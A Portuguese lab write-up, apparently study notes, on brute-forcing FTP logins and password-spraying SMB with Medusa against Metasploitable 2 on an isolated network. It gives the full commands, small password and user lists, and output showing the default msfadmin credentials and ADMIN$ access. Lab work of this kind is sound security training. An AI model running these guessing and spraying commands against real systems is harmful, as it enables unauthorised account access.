# Teste de autenticação FTP com Medusa

## O que foi feito?

Depois de identificar a porta 21 aberta no Metasploitable, utilizei a Medusa para fazer um teste simples de login no FTP.

Antes, executei:

```bash
medusa -d
```

Esse comando mostrou os módulos disponíveis e confirmei que o módulo `ftp` estava instalado.

## 1. Criar uma lista pequena de senhas

Para o teste, criei um arquivo com três senhas:

```bash
printf '%s\n' '123456' 'password' 'msfadmin' > senhas-ftp.txt
```

O arquivo foi criado apenas no Kali para esta atividade e não foi enviado ao GitHub.

## 2. Executar o teste

Comando utilizado:

```bash
medusa -h 192.168.56.102 -u msfadmin -P senhas-ftp.txt -M ftp -t 1 -f -v 4
```

Explicação dos parâmetros:

- `-h`: endereço IP do Metasploitable.
- `-u`: usuário que será testado.
- `-P`: arquivo com a lista de senhas.
- `-M ftp`: módulo usado para testar o FTP.
- `-t 1`: executa uma tentativa por vez.
- `-f`: para depois de encontrar uma combinação válida.
- `-v 4`: mostra mais detalhes do resultado.

## 3. Resultado

A Medusa retornou:

```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.102
User: msfadmin Password: msfadmin [SUCCESS]
```

A ferramenta encontrou a combinação de usuário e senha `msfadmin` / `msfadmin`.

## O que aprendi?

O teste mostrou que a Medusa consegue testar uma lista de senhas em um serviço de rede. Neste caso, a senha padrão do laboratório estava na lista e foi encontrada.

Em um ambiente real, senhas padrão devem ser trocadas e os acessos devem ser protegidos. Também é importante limitar e monitorar tentativas de login.

> Este teste foi feito somente no Metasploitable 2, em uma rede Host-Only criada para estudo.


## Teste de password spraying no SMB

Também fiz um teste simples no compartilhamento SMB do Metasploitable.

Primeiro, criei um arquivo com dois usuários encontrados no próprio laboratório:

```bash
printf '%s\\n' 'msfadmin' 'user' > usuarios-smb.txt
```

Depois, usei uma única senha para testar as duas contas:

```bash
medusa -h 192.168.56.102 -U usuarios-smb.txt -p msfadmin -M smbnt -t 1 -v 4
```

### Resultado

A Medusa informou:

```text
ACCOUNT FOUND: [smbnt] Host: 192.168.56.102
User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

O resultado mostrou que a combinação usada para `msfadmin` foi aceita e que essa conta conseguiu acesso ao compartilhamento administrativo `ADMIN$`. Não apareceu uma mensagem de sucesso para a conta `user`.

Esse teste é um exemplo de password spraying: usar uma mesma senha para testar mais de uma conta. Foi realizado somente no Metasploitable, dentro da rede isolada do laboratório.
